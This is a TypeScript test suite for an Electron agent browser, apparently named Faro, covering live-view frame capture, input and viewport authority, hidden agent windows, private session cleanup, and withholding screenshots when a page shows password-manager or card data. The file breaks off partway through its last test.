// Electron and page-script fixtures below are intentionally dynamic: their explicit any annotations describe the
// VM stand-ins, while imports of Faro modules keep their real types checked by tsconfig.test.json.
import { createRequire } from 'node:module'
import { test } from 'node:test'
import { AgentOpened } from '../src/agent-profile.ts'
import { browserStorageFixture } from './support/browser-storage-fixture.ts'
const require = createRequire(import.meta.url)
const fs = require('node:fs');
const vm = require('node:vm');
const assert = require('node:assert/strict');
const { EventEmitter } = require('node:events');
const { createHash } = require('node:crypto');
const input = require('../src/remote-input.ts');
const { randomUUID } = require('node:crypto');
const esbuild = require('esbuild');
const file = new URL('../src/agent-browser.ts', import.meta.url);
const source = fs.readFileSync(file, 'utf8');
const classSource = source.slice(source.indexOf('export class AgentBrowser')).replace('export class AgentBrowser', 'class AgentBrowser') + '\nglobalThis.AgentBrowser = AgentBrowser';
const js = esbuild.transformSync(classSource, {loader:'ts', format:'cjs'}).code;
let wcId = 0;
class Contents extends EventEmitter {
  mainFrame: any;
  constructor() { super(); this.id = ++wcId; this.title = 'Example Domain'; this.destroyed = false; this.events= [] as any[]; this.scripts= [] as any[]; this.takesText=true; this.mainFrame={executeJavaScript:async(script: any)=>(typeof script==='string'&&script.includes('isContentEditable')?this.takesText:[])}; }
  sendInputEvent(e: any) { this.events.push(e); }
  capturePage() { return this.capture(); }
  setWindowOpenHandler(handler: any) { this.openHandler = handler; }
  setBackgroundThrottling(allowed: any) { this.throttled = allowed; }
  setAudioMuted(muted: any) { this.muted = muted; }
  loadURL(url: any) { this.url = url; return Promise.resolve(); }
  getTitle() { return this.title; }
  getURL() { return this.url || 'https://example.com/'; }
  isLoading() { return false }
  isDestroyed() { return this.destroyed; }
  executeJavaScript(script: any) { this.scripts.push(script); return Promise.resolve(); }
  close() { this.destroyed = true; this.emit('destroyed'); }
}
class Window extends EventEmitter {
  constructor() { super(); this.webContents = new Contents(); this.visible = false; this.destroyed = false; this.contentView = { addChildView(){}, removeChildView(){} }; }
  isDestroyed() { return this.destroyed; }
  isVisible() { return this.visible; }
  isFocused() { return this.focused || false; }
  getContentSize() { return this.size || [1280, 900]; }
  getContentBounds() { const [width,height]=this.getContentSize();return {x:0,y:0,width,height}; }
  setContentSize(w: any,h: any) { this.size=[w,h]; this.emit('resize'); }
  setTitle(title: any) { this.title = title; }
  show() { this.visible = true; this.emit('show'); }
  showInactive() { this.visible = true; this.emit('show'); }
  hide() { this.visible = false; this.emit('hide'); }
  focus() { this.focused = true; this.emit('focus'); }
  close() { const e: any={preventDefault(){this.prevented=true}}; this.emit('close', e); if (!e.prevented) this.destroy(); }
  destroy() { this.destroyed = true; this.webContents.close(); this.emit('closed'); }
}
class Socket extends EventEmitter {
  static OPEN=1;
  constructor(){ super(); this.readyState=1; this.sent= [] as any[]; }
  send(data: any){this.sent.push(JSON.parse(data));}
  async receive(message: any){for(const listener of this.listeners('message')) await listener(JSON.stringify(message));}
  close(){this.readyState=3;this.emit('close');}
}
// Storage/tracing dependencies live outside the extracted class; keep their real contract in this VM.
const storageFixture = browserStorageFixture();
const { storageIpc, storageBaseline, profileOrigins, tracing, tracedPages, session: storageSession } = storageFixture;
// The Mac's clipboard as Electron gives it (one item with its formats; writing some formats leaves the others), and never the real one.
const board: { data: Record<string, any>; unreadable: boolean; unwritable: boolean } = { data: {}, unreadable: false, unwritable: false };
class ClipboardItem { data: any; types: string[]; constructor(data: any) { this.data = data; this.types = Object.keys(data); } async getType(type: any) { if (board.unreadable) throw new Error('unreadable'); return this.data[type]; } }
const clipboard = {
  read: async () => (Object.keys(board.data).length ? [new ClipboardItem(board.data)] : []),
  readText: async () => board.data['text/plain'] ?? '',
  write: async (items: any) => { if (board.unwritable) throw new Error('unwritable'); board.data = { ...board.data, ...items[0].data }; },
  clear: () => { board.data = {}; },
};
const context: any = {
  clipboard, ClipboardItem, app:{getPath:()=>'/datos'}, sweepPassPackages:async()=>{}, origins:()=>profileOrigins,
  storage:()=>storageBaseline,traces:()=>tracing,tracedPages,
  liveViewToken: require('../../shared/live-view.ts').liveViewToken, BrowserWindow:Window, WebSocket:Socket, ...input, randomUUID, Buffer,
  Map,Set,Date,Promise,JSON,String,Number,Math,URL,Error,Boolean,encodeURIComponent,
  setInterval:()=>0,clearInterval:()=>{},setTimeout:()=>({unref(){}}),clearTimeout:()=>{},
  harden:()=>storageSession,LEGACY_PARTITION:'synthetic', ...require('../src/live-frame.ts'),MAX_WINDOWS:6,IDLE_MS:1800000,ROOMY_IDLE_MS:7200000,
  tx:(x: any)=>x,collaborationPages:new Map(),agentOpened:new AgentOpened(),ownLocalUrl:()=>false,privateProfiles:new Set(),NEEDS_PAGE: new Set(),
  ...require('../../shared/verification-providers.ts'), ...require('../../shared/vault-hosts.ts'), takeChallengeResponse: () => undefined,
  withoutValues: require('../src/agent-page.ts').withoutValues, holdsValue: null,
  hostOf:(raw: any)=>new URL(raw).hostname,siteOf:require('../src/agent-profile.ts').siteOf,setOwnLocal:()=>{},
  passPicture:(p: any)=>({file:`/datos/pass-web/${p}.json`,partition:p}),passPictures:()=>'/datos/pass-web',oldPassPictures:()=>'/datos/viejo-pass-web',agentPartition:()=>true,endLeftoverWebSessions:async()=>{},flushSoon:()=>{},DIALOGS:'',STAYS:'',stillborn:new Set(),...require('../src/agent-popup.ts'),
  // Page scripts are named here, never run: these pages answer none of them.
  pageScript:()=>'page-script',viewState:null,tapPoint:null,wheelTrack:null,
};
vm.runInNewContext(js, context);
async function fresh(): Promise<any> {
  const socket = new Socket();
  const browser = new context.AgentBrowser('http://fixture.invalid','fixture',()=>true,async()=>socket);
  await browser.connect();
  const session = browser.session('fixture','synthetic');
  return {socket,browser,session};
}

test('the storage fixture tracks normal and private windows and releases both trackers when their contents go', async () => {
  const { socket, browser, session: s } = await fresh();
  const wc = s.win.webContents;
  const baseline = (contents: any, origin: string) => {
    const event = { sender: contents, senderFrame: { origin, parent: null }, returnValue: undefined };
    storageIpc.emit('faro:storage-baseline', event, false);
    return event;
  };
  assert.equal(storageBaseline.tracked(wc.id), true);
  assert.equal(tracedPages.has(wc.id), false);
  baseline(wc, 'https://normal.fixture.invalid');
  assert.ok(profileOrigins.origins(s.partition).includes('https://normal.fixture.invalid'));
  baseline(new Contents(), 'https://untracked.fixture.invalid');
  assert.equal(profileOrigins.origins(s.partition).includes('https://untracked.fixture.invalid'), false);
  const originalWindow = s.win;
  await socket.receive({ id: 'fixture-private', op: 'forgetIncognito', params: { keep: ['fixture'] } });
  assert.equal(socket.sent.find((m: any) => m.id === 'fixture-private').error, undefined);
  assert.equal(s.win, originalWindow);
  assert.equal(tracedPages.get(wc.id), 'fixture');
  baseline(wc, 'https://private.fixture.invalid');
  await new Promise<void>(resolve => setImmediate(resolve));
  assert.equal(profileOrigins.origins(s.partition).includes('https://private.fixture.invalid'), false);
  assert.ok(storageFixture.traceData[`${s.partition}\nfixture`]!.origins.includes('https://private.fixture.invalid'));
  await socket.receive({ id: 'fixture-private-ended', op: 'forgetIncognito', params: { keep: [] } });
  assert.equal(socket.sent.find((m: any) => m.id === 'fixture-private-ended').error, undefined);
  assert.equal(storageBaseline.tracked(wc.id), false);
  assert.equal(tracedPages.has(wc.id), false);
  assert.equal(storageFixture.traceData[`${s.partition}\nfixture`], undefined);
  browser.stop();
});

test('C136: quitting while the browser bridge is dialing handles the late connecting socket error', async () => {
  let deliver!: (socket: unknown) => void
  let dialed!: () => void
  const started = new Promise<void>((resolve) => { dialed = resolve })
  const browser = new context.AgentBrowser('http://fixture.invalid', 'FAKE', () => true, () => {
    dialed()
    return new Promise((resolve) => { deliver = resolve })
  })
  const pending = browser.connect()
  await started
  browser.stop()
  const socket = Object.assign(new EventEmitter(), { terminated: 0, terminate(this: import('node:events').EventEmitter & { terminated: number }) {
    this.terminated++
    this.emit('error', new Error('WebSocket was closed before the connection was established'))
  } })
  deliver(socket)
  await pending
  assert.equal(socket.terminated, 1)
  assert.equal(socket.listenerCount('open'), 0, 'a stopped browser never sends authentication')
})


function img(w: any,h: any){return {isEmpty:()=>false,getSize:()=>({width:w,height:h}),resize:({width}: any)=>img(width,Math.round(h*width/w)),toJPEG:()=>Buffer.from(`${w}:${h}`),toBitmap:()=>Buffer.from([0,0,0,255,255,255,255,255])};}
async function live(): Promise<any> {
 const fixture = await fresh(), {browser,session:s}=fixture;
 s.control='person';s.watched=true;s.drive=true;s.editAt=Date.now();browser.watched.add('fixture');
 s.win.webContents.capture=async()=>img(...s.win.getContentSize() as [number, number]);
 await browser.sendFrame('fixture',s);
 return fixture;
}
function scope(s: any){return {viewId:s.liveView?.id};}

test('a picture for the agent taken while the page became a password manager\'s, or while the Cofre wrote into it, is not given',async()=>{
 const {browser,session:s}=await fresh();const wc=s.win.webContents;
 wc.capture=async()=>img(1280,900);
 const shot=await browser.picture(s);assert.equal(shot.url,'https://example.com/');assert.ok(s.shot,'a picture of an ordinary page is given, with what its x/y are of');
 // The page moves to the manager while the picture is being taken: asked before, it was still the shop.
 wc.capture=async()=>{wc.url='https://vault.bitwarden.com/#/vault';return img(1280,900)};
 assert.equal(await browser.picture(s),null);assert.equal(s.shot,undefined,'no pixels are left to press by');
 // The Cofre writes into the page while the picture is being taken.
 wc.url='https://example.com/pago';wc.capture=async()=>{s.secretOnPage=true;return img(1280,900)};
 assert.equal(await browser.picture(s),null);assert.equal(s.shot,undefined);
 s.secretOnPage=false;wc.capture=async()=>img(1280,900);assert.ok(await browser.picture(s));
});

test('an in-flight capture spanning resize is discarded, never relabelled with new dimensions',async()=>{
 const {socket,browser,session:s}=await live();socket.sent= [] as any[];
 let release: any;const began=new Promise<void>(start=>{s.win.webContents.capture=()=>new Promise(r=>{release=r;start()})});
 const pending=browser.sendFrame('fixture',s);
 // The page's scroll position is asked first (her tap names the picture): the capture begins right after.
 await began;
 browser.viewport('fixture',{width:393,height:640},{viewportId:'viewport-b'});
 release(img(1280,900));await pending;
 assert.equal(socket.sent.filter((x: any)=>x.type==='frame').length,0);assert.equal(s.capturing,false);
 s.win.webContents.capture=async()=>img(...s.win.getContentSize() as [number, number]);await browser.sendFrame('fixture',s);
 const frame=socket.sent.find((x: any)=>x.type==='frame');assert.equal(frame.w,393);assert.equal(frame.h,640);assert.equal(frame.viewportId,'viewport-b');
 assert.equal(frame.imageW,393);assert.equal(frame.imageH,640);
});

test('each picture she can tap goes out with its own name and how the page was scrolled in it; one taken while it scrolled says between what',async()=>{
 const {socket,browser,session:s}=await live();
 // The page answers its scroll version (agent-page.ts viewState): still at 7, then moving while the picture is taken.
 let n=7,moving=false;s.win.webContents.mainFrame.executeJavaScript=async()=>({n:moving?++n:n});
 const next=async()=>{socket.sent= [] as any[];s.lastFrame=undefined;await browser.sendFrame('fixture',s);return socket.sent.find((x: any)=>x.type==='frame')};
 const first=await next(),second=await next();
 assert.match(first.frameId,/^f\d+$/);assert.notEqual(second.frameId,first.frameId,'a name is never reused');
 assert.deepEqual({...s.frames.get(first.frameId,s.liveView.id)},{view:s.liveView.id,n:7,to:7});
 assert.equal(s.frames.get(first.frameId,'another-view'),undefined,'a picture of another view is not this one');
 moving=true;const blurred=await next();
 assert.deepEqual({...s.frames.get(blurred.frameId,s.liveView.id)},{view:s.liveView.id,n:8,to:9});
 // The same pixels, taken again once the page is still, go out anew: a picture of one position.
 moving=false;socket.sent= [] as any[];await browser.sendFrame('fixture',s);
 const still=socket.sent.find((x: any)=>x.type==='frame');assert.ok(still,'the still picture was skipped as a repeat');assert.deepEqual({...s.frames.get(still.frameId,s.liveView.id)},{view:s.liveView.id,n:9,to:9});
 // While the agent drives nobody taps: the page is not asked, and the picture has no name.
 s.control='agent';s.controlId=undefined;s.win.webContents.mainFrame.executeJavaScript=async()=>{throw new Error('fixture_not_asked')};
 assert.equal((await next()).frameId,undefined);
});

test('her tap goes where the content of the picture she saw is now; when that cannot be told it is not sent and she is told',async()=>{
 const {socket,browser,session:s}=await live();const wc=s.win.webContents;
 const seen=s.frames.add({view:s.liveView.id,n:3,to:3});
 // The page says where that point of the picture is now (agent-page.ts tapPoint): 130 px higher.
 let answer: any={x:100/1280,y:(400-130)/900};const asked= [] as any[];wc.mainFrame.executeJavaScript=async(script: any)=>{asked.push(script);return answer};
 const tap=async(frameId?: string)=>{wc.events= [] as any[];socket.sent= [] as any[];browser.input('fixture',[{t:'tap',x:100/1280,y:400/900}],{...scope(s),...(frameId?{frameId}:{})});await s.inputs;return wc.events.find((e: any)=>e.type==='mouseDown')};
 const refused=()=>socket.sent.some((x: any)=>x.type==='input-rejected'&&x.code==='input_unavailable');
 let down=await tap(seen);assert.equal(down.x,100);assert.equal(down.y,270);assert.equal(refused(),false);
 // No name (an app that does not send one): the point as it came, and the page is not asked.
 asked.length=0;down=await tap();assert.equal(down.y,400);assert.equal(asked.includes('page-script'),false);
 // The content went out of view, or the picture was taken mid-scroll and its two ends disagree (the page answers nothing);
 // a picture not remembered; one of another view.
 answer=null;assert.equal(await tap(seen),undefined);assert.equal(refused(),true);
 answer={x:.1,y:.3};
 for(const frameId of ['f999',s.frames.add({view:'another-view',n:3,to:3})]){assert.equal(await tap(frameId),undefined,frameId);assert.equal(refused(),true,frameId)}
 // An answer that is not a point of the view is not one either.
 for(answer of [{x:2,y:.3},{x:.1},{x:NaN,y:.3},'here']){assert.equal(await tap(seen),undefined);assert.equal(refused(),true)}
});

test('her first wheel after a pause notes where the scrollers under it are before they move; the ones that follow are just sent',async()=>{
 const {browser,session:s}=await live();const wc=s.win.webContents;const seen=s.frames.add({view:s.liveView.id,n:1,to:1});
 const asked= [] as any[];wc.mainFrame.executeJavaScript=async(script: any)=>{asked.push(script);return 1};
 const wheel=async()=>{browser.input('fixture',[{t:'wheel',x:.5,y:.5,dx:0,dy:-40}],{...scope(s),frameId:seen});await s.inputs};
 await wheel();assert.equal(asked.filter(x=>x==='page-script').length,1);assert.equal(wc.events.filter((e: any)=>e.type==='mouseWheel').length,1);
 await wheel();await wheel();assert.equal(asked.filter(x=>x==='page-script').length,1);assert.equal(wc.events.filter((e: any)=>e.type==='mouseWheel').length,3);
 assert.ok(Date.now()-s.wheelAt<1000);
});

test('old, missing, malformed and queued view authority is rejected; A → B → A requires a new generation',async()=>{
 const {browser,session:s}=await live();const old=scope(s);
 let release: any;s.inputs=new Promise(r=>release=r);
 browser.input('fixture',[{t:'tap',x:.5,y:.5}],old);
 browser.viewport('fixture',{width:393,height:640},{viewportId:'b'});
 browser.viewport('fixture',{width:1280,height:900},{viewportId:'a-again'});
 release();await s.inputs;assert.equal(s.win.webContents.events.length,0);
 await browser.sendFrame('fixture',s);assert.notEqual(scope(s).viewId,old.viewId);
 for(const invalid of [old,{}, {viewId:'x'.repeat(81)}, {...scope(s),controlId:'foreign-holder'}]) browser.input('fixture',[{t:'tap',x:.5,y:.5}],invalid);
 await s.inputs;assert.equal(s.win.webContents.events.length,0);
 browser.input('fixture',[{t:'tap',x:100/1280,y:200/900}],scope(s));await s.inputs;
 const down=s.win.webContents.events.find((e: any)=>e.type==='mouseDown');assert.equal(down.x,100);assert.equal(down.y,200);
 assert.equal(s.win.isVisible(),false);assert.equal(s.win.isFocused(),false);
});

test('native resize, restore and document replacement revoke a captured view',async()=>{
 for(const change of [(b: any,s: any)=>s.win.setContentSize(393,640),(b: any,s: any)=>{s.restore=[1280,900];b.restoreViewport(s)},(b: any,s: any)=>s.win.webContents.emit('did-navigate')]) {
  const {browser,session:s}=await live(),old=scope(s);change(browser,s);
  browser.input('fixture',[{t:'key',key:'Enter'}],old);await s.inputs;assert.equal(s.win.webContents.events.length,0);
 }
});

test('capture setup errors release the latch so a fresh image can recover',async()=>{
 const {socket,browser,session:s}=await live();const get=s.win.getContentSize.bind(s.win);
 s.win.getContentSize=()=>{throw Error('SYNTHETIC_PRIVATE_ERROR')};await browser.sendFrame('fixture',s);
 assert.equal(s.capturing,false);assert.ok(!JSON.stringify(socket.sent).includes('SYNTHETIC_PRIVATE_ERROR'));
 s.win.getContentSize=get;s.captureRetryAt=0;s.lastFrame=undefined;const before=socket.sent.filter((x: any)=>x.type==='frame').length;
 await browser.sendFrame('fixture',s);assert.equal(socket.sent.filter((x: any)=>x.type==='frame').length,before+1);
});

test('private view authority requires its exact surface, and native private resizing revokes it',async()=>{
 const {socket,browser,session:s}=await live(),win=new Window();win.webContents.capture=async()=>img(...win.getContentSize() as [number, number]);
 browser.passes.set('synthetic',{active:true,conversationId:'fixture',window:win,surfaceId:'private-1'});
 await browser.sendFrame('fixture',s);const privateScope={...scope(s),private:true,surfaceId:'private-1'};
 browser.input('fixture',[{t:'tap',x:.5,y:.5}],scope(s));await s.inputs;assert.equal(win.webContents.events.length,0);
 browser.input('fixture',[{t:'tap',x:.5,y:.5}],privateScope);await s.inputs;assert.ok(win.webContents.events.length);
 win.webContents.events= [] as any[];win.setContentSize(393,640);win.setContentSize(1280,900);
 browser.input('fixture',[{t:'tap',x:.5,y:.5}],privateScope);await s.inputs;assert.equal(win.webContents.events.length,0);
 const privateFrame=socket.sent.filter((x: any)=>x.type==='frame').at(-1);assert.equal(privateFrame.private,true);assert.equal(privateFrame.surfaceId,'private-1');
});


test('Faro quitting with a Pass view open ends its Proton web session too; at start, what a view left before is ended before the bridge connects', async () => {
 const {browser,session:s}=await fresh();const done= [] as any[];
 const pass={active:true,conversationId:'fixture',stop:async()=>{done.push('stop')},endWebSessions:async()=>{done.push('web')}};browser.passes.set(s.partition,pass);
 // Its own cleanup when the bridge closes may not get to run before the process ends: quitting starts it itself.
 browser.ws=undefined;browser.stop();for(let i=0;i<5;i++)await Promise.resolve();
 assert.deepEqual(done,['stop','web']);
 // The next start: nothing is dialled until the leftovers are ended.
 const order= [] as any[];let release: any,entered: any;const leftovers=new Promise(r=>{release=r}),started=new Promise(r=>{entered=r});
 const before=context.endLeftoverWebSessions,sweep=context.sweepPassPackages;context.sweepPassPackages=async()=>{order.push('packages')};context.endLeftoverWebSessions=async(dir: any)=>{order.push(`leftovers ${dir}`);entered();await leftovers};
 try{
  const next=new context.AgentBrowser('http://fixture.invalid','fixture',()=>true,async()=>{order.push('dial');return new Socket()});
  const connecting=next.connect();await started;
  assert.deepEqual(order,['packages','leftovers /datos/pass-web']);
  release();await connecting;assert.deepEqual(order,['packages','leftovers /datos/pass-web','dial']);
  next.stop();
 }finally{context.endLeftoverWebSessions=before;context.sweepPassPackages=sweep}
});

test('private cleanup failure before pointer cancellation keeps the human surface and ownership', async () => {
 const {browser,session:s}=await live();let stops=0;
 const pass={active:true,conversationId:'fixture',stop:async()=>{stops++},endWebSessions:async()=>{}};browser.passes.set(s.partition,pass);
 s.pointer={cancel:async()=>{throw new Error('fixture_missing_ack')}};
 await assert.rejects(browser.finishPass(s.partition,'done'));
 assert.equal(stops,0);assert.equal(s.win.isDestroyed(),false);assert.equal(s.control,'person');
 assert.equal(browser.sessions.get('fixture'),s);assert.equal(s.pointerError,true);
});

test('a frame without a drag guard rejects before native down and leaves taps usable', async () => {
 const {browser,session:s,socket}=await live();
 context.pointerFrame=async()=>{throw new Error('fixture_unguarded_frame')};
 browser.input('fixture',[{t:'down',x:.5,y:.5}],scope(s));await s.inputs;
 assert.equal(s.win.webContents.events.length,0);assert.equal(!!s.pointerError,false);
 assert.deepEqual(JSON.parse(JSON.stringify(socket.sent.at(-1))),{type:'input-rejected',sessionKey:'fixture',code:'drag_unavailable'});
 browser.input('fixture',[{t:'tap',x:.5,y:.5}],scope(s));await s.inputs;
 assert.equal(s.win.webContents.events.filter((e: any)=>e.type==='mouseDown').length,1);
 delete context.pointerFrame;
});

test('legacy resize without viewport authority cannot alter geometry, image identity or an active gesture', async () => {
 const {browser,session:s}=await live();const view=s.liveView;let cancellations=0;
 s.pointer={cancel:async()=>{cancellations++}};s.drag={on:true};s.viewportId='current-phone';
 await browser.viewport('fixture',{width:393,height:640});
 assert.deepEqual(s.win.getContentSize(),[1280,900]);assert.equal(s.liveView,view);assert.equal(s.viewportId,'current-phone');assert.equal(cancellations,0);assert.equal(s.drag.on,true);
});

test('viewport cannot cross session replacement or a new control acquisition during native cancellation', async () => {
 for(const replace of [true,false]) {
  const {browser,session:s}=await live();s.controlId='first';let finish: any;
  s.pointer={cancel:()=>new Promise(r=>finish=r)};
  const pending=browser.viewport('fixture',{width:393,height:640},{viewportId:'phone',controlId:'first'});
  if(replace)browser.sessions.set('fixture',{...s});else s.controlId='second';
  finish();await pending;assert.deepEqual(s.win.getContentSize(),[1280,900]);assert.equal(s.viewportId,undefined);
 }
});


test('viewport restore also stays with its captured session and control acquisition', async () => {
 const {browser,session:s}=await live();s.controlId='first';s.restore=[800,600];let finish: any;
 s.pointer={cancel:()=>new Promise(r=>finish=r)};const pending=browser.restoreViewport(s);
 s.controlId='second';finish();await pending;assert.deepEqual(s.win.getContentSize(),[1280,900]);assert.deepEqual(s.restore,[800,600]);
});

/** Everything that could make a window visible on her Mac, counted. */
function watchWindow(win: any){const shown= [] as any[];for(const name of ['show','showInactive','focus','moveTop','setAlwaysOnTop','restore']){const real=win[name]?.bind(win);win[name]=(...args: any[])=>{shown.push(name);return real?.(...args)}}return shown}

test('the agent\'s window is never shown: taken by her, handed over by the agent, given back, or asked to close', async () => {
 const {browser,session:s,socket}=await fresh();const shown=watchWindow(s.win);
 // «Tomar el control» on the live picture (the bridge's `take`): hers, and the window stays where it is.
 await socket.receive({id:'take-1',op:'take',params:{sessionKey:'fixture'}});
 const took=socket.sent.find((m: any)=>m.id==='take-1');assert.equal(took.result.holder,'person');assert.equal(typeof took.result.controlId,'string');
 assert.equal(s.control,'person');assert.equal(s.reason,'person');
 assert.deepEqual(socket.sent.filter((m: any)=>m.type==='control').map((m: any)=>[m.holder,m.reason]),[['person','person']]);
 assert.deepEqual(shown,[]);assert.equal(s.win.isVisible(),false);
 // There is no way to ask for the window: the old `show` and `visibility` operations are gone.
 for(const op of ['show','visibility']){await socket.receive({id:`gone-${op}`,op,params:{sessionKey:'fixture',visible:true}});assert.match(socket.sent.find((m: any)=>m.id===`gone-${op}`).error,/Operación desconocida/)}
 // Given back from the conversation: nothing to hide, because nothing was shown.
 assert.equal(await browser.handBack('fixture','done',s.controlId,'live'),true);assert.equal(s.control,'agent');
 // The agent hands it over (browser_handoff): «Te toca» is in the conversation, not on the Mac's screen.
 await socket.receive({id:'takeover-1',op:'takeover',params:{sessionKey:'fixture'}});assert.equal(s.control,'person');assert.equal(s.reason,'handoff');
 assert.deepEqual(shown,[]);assert.equal(s.win.isVisible(),false);
 // A close that comes anyway is not obeyed and is nobody's «done»: she still holds it, the page is still there.
 socket.sent= [] as any[];s.win.close();
 assert.equal(s.win.isDestroyed(),false);assert.equal(s.control,'person');assert.equal(socket.sent.some((m: any)=>m.type==='control'),false);
 assert.deepEqual(shown,[]);
});

test('her «Listo, sigue», or a verification passed while she held the window, gives the agent what she typed by hand; a hold ended without her gives nothing', async () => {
 const named=context.pageScript;context.giveTyped='give-typed';context.pageScript=(fn: any,a: any)=>fn==='give-typed'?'give-typed':named(fn,a);
 try{
  const {browser,session:s}=await fresh();const ran= [] as any[];const frame=s.win.webContents.mainFrame;frame.framesInSubtree= [] as any[];
  const plain=frame.executeJavaScript;frame.executeJavaScript=async (script: any)=>{ran.push(String(script));return plain(script)};
  const ends=async(how: any,source: any,reason='person')=>{browser.takeControl('fixture',reason);if(how==='verified')s.challenge={w:1280,h:900};ran.length=0;assert.equal(await browser.handBack('fixture',how,s.controlId,source),true,how);return ran.includes('give-typed')};
  assert.equal(await ends('released','release','handoff'),false,'a Stop gives nothing');
  assert.equal(await ends('done','live'),true,'her «Listo, sigue»');
  assert.equal(await ends('verified','verdict','handoff'),true,'as after her press');
  // Taking the window again takes back nothing she gave: only a field she types in again is hers again (remote-input.ts).
  ran.length=0;browser.takeControl('fixture','person');assert.equal(ran.includes('give-typed'),false);
  assert.match(input.focusProbe(true),/removeAttribute\('data-faro-given'\)/);assert.match(input.takesText(true),/removeAttribute\('data-faro-given'\)/);
  await browser.handBack('fixture','released',s.controlId,'release');
 }finally{context.pageScript=named;delete context.giveTyped}
});

test('no code path of the agents\' browser shows, raises or focuses a session window; nothing draws a bar in it', () => {
 const whole=source.slice(0,source.indexOf('class PassExtension')>0?source.indexOf('class PassExtension'):source.length);
 assert.equal(/\b(win|child|popup|from|under|main)\.(show|showInactive|focus|moveTop|setAlwaysOnTop)\(/.test(whole),false);
 // Every window is made hidden: the one the agent opens, and the one Chromium makes for a page's pop-up.
 assert.equal((whole.match(/new BrowserWindow\(\{\s*show: false,/g)||[]).length,(whole.match(/new BrowserWindow\(/g)||[]).length);
 assert.match(whole,/overrideBrowserWindowOptions: \{ show: false, /);
 assert.equal(/WebContentsView|BAR_HTML|CLAIM_HTML|faro:devolver|faro:tomar|addChildView/.test(whole),false);
 // A done that is hers comes only from the live view in the conversation.
 assert.match(whole,/if \(how === 'done' && \(!expected \|\| source !== 'live'\)\) return false/);
});

test('a page that has not drawn yet does not replace the picture she has: she is told it is loading', async () => {
 const {browser,session:s,socket}=await fresh();s.watched=true;browser.watched.add('fixture');
 const flat={isEmpty:()=>false,getSize:()=>({width:1280,height:900}),resize(){return this},toJPEG:()=>Buffer.from('white'),toBitmap:()=>Buffer.alloc(64,255)};
 let now=img(1280,900);s.win.webContents.capture=async()=>now;
 await browser.sendFrame('fixture',s);
 assert.equal(socket.sent.filter((m: any)=>m.type==='frame').length,1,'a good picture goes out');
 socket.sent= [] as any[];now=flat;s.documentAt=Date.now();
 await browser.sendFrame('fixture',s);await browser.sendFrame('fixture',s);
 assert.equal(socket.sent.some((m: any)=>m.type==='frame'),false,'the blank one is held back');
 assert.deepEqual(socket.sent.filter((m: any)=>m.type==='stream').map((m: any)=>m.state),['loading']);
 // The page draws: its picture goes out at once.
 socket.sent= [] as any[];now=img(1280,900);await browser.sendFrame('fixture',s);
 assert.equal(socket.sent.filter((m: any)=>m.type==='frame').length,1);
 // A page that stays blank past its time is shown as it is: a white page is a page.
 socket.sent= [] as any[];now=flat;s.documentAt=Date.now()-60_000;s.gate.flatSince=Date.now()-60_000;await browser.sendFrame('fixture',s);
 assert.equal(socket.sent.filter((m: any)=>m.type==='frame').length,1);
});

test('one picture that cannot be made keeps the last one («cargando»); only failing again and again is an error', async () => {
 const {browser,session:s,socket}=await fresh();s.watched=true;browser.watched.add('fixture');
 s.win.webContents.capture=async()=>{throw new Error('fixture_viz')};s.win.webContents.debugger={sendCommand:async()=>{throw new Error('fixture_cdp')}};
 context.acquireBrowserDebugger=()=>()=>{};context.sleep=async()=>{};
 const states=()=>socket.sent.filter((m: any)=>m.type==='stream').map((m: any)=>m.state);
 await browser.sendFrame('fixture',s);assert.deepEqual(states(),['loading']);
 s.captureRetryAt=0;await browser.sendFrame('fixture',s);s.captureRetryAt=0;s.streamAt=0;await browser.sendFrame('fixture',s);
 assert.equal(states().at(-1),'error');assert.equal(socket.sent.some((m: any)=>m.type==='frame'),false);
});

test('explicit remote cancel is scoped and ends the original press without native up events', async () => {
 const {browser,session:s}=await live();let cancelled=0;s.pointer={cancel:async()=>{cancelled++}};s.drag={on:true};
 browser.input('fixture',[{t:'cancel'}],{viewId:'stale'});await s.inputs;assert.equal(cancelled,0);
 browser.input('fixture',[{t:'cancel',text:'discard',x:.5}],scope(s));await s.inputs;
 assert.equal(cancelled,1);assert.equal(s.win.webContents.events.length,0);assert.equal(s.pointer,undefined);assert.equal(s.drag.on,false);
});

// ── Her card and her Cofre in a page that is being watched ──

/** A window being watched from a conversation, whose page takes what the Cofre fills (the frame's own script is not run here). */
async function fillable(): Promise<any> {
 const fixture=await fresh(),{browser,session:s}=fixture;s.watched=true;browser.watched.add('fixture');
 s.win.webContents.capture=async()=>img(1280,900);s.win.webContents.insertText=async()=>{};
 const frame={url:'https://example.com/',origin:'https://example.com',parent:null},writes= [] as any[];
 // The script that writes (agent-page.ts writeSecret) stands here as the mark it leaves on the field.
 Object.assign(context,{...require('../src/agent-profile.ts'),within:(host: any,domain: any)=>host===domain||host.endsWith('.'+domain),ALLOW_LOCAL:false,writeSecret:'data-faro-secret',pageScript:(fn: any)=>fn==='data-faro-secret'?fn:'pointer-probe',clickProbe:null,paintBrowserCursor(){},focusProbe:()=>'focus-probe'});
 browser.target=()=>({frame,ref:'e1'});
 browser.exec=async(_frame: any,script: any)=>{if(script==='pointer-probe')return {x:10,y:10};if(String(script).includes('data-faro-secret')){writes.push(script);return 'ok'}return [1280,900]};
 const fill=async(kind: any,value='4242424242424242')=>{const id=randomUUID();await fixture.socket.receive({id,op:'fill',params:{sessionKey:'fixture',ref:'e1',value,expectedDomain:'example.com',kind}});return fixture.socket.sent.find((m: any)=>m.id===id)};
 const pictures=async()=>{for(let i=0;i<20&&s.capturing;i++)await new Promise(r=>setImmediate(r));fixture.socket.sent= [] as any[];s.captureRetryAt=0;s.streamAt=0;s.lastFrame=undefined;await browser.sendFrame('fixture',s);return {frames:fixture.socket.sent.filter((m: any)=>m.type==='frame').length,stream:fixture.socket.sent.filter((m: any)=>m.type==='stream').map((m: any)=>[m.state,m.code])}};
 return {...fixture,writes,fill,pictures};
}

test('a page the agent filled her card into is not pictured while the agent drives it; she sees it once she takes it, and pictures come back with the next page', async () => {
 const {browser,session:s,fill,pictures,writes}=await fillable();
 assert.equal((await pictures()).frames,1,'an ordinary page is seen');
 // A login from the Cofre (the page masks its password field itself): she still sees what Faro is doing.
 assert.deepEqual((await fill('login','una-clave')).result,{ok:true});
 assert.equal(s.secretOnPage,true);assert.equal((await pictures()).frames,1);
 // Her card: number, expiry and code are on the page as written.
 assert.deepEqual((await fill('card')).result,{ok:true});assert.equal(writes.length,2);
 assert.deepEqual(await pictures(),{frames:0,stream:[['withheld','card_data']]});
 // She takes the window: she is the one driving it, and sees it.
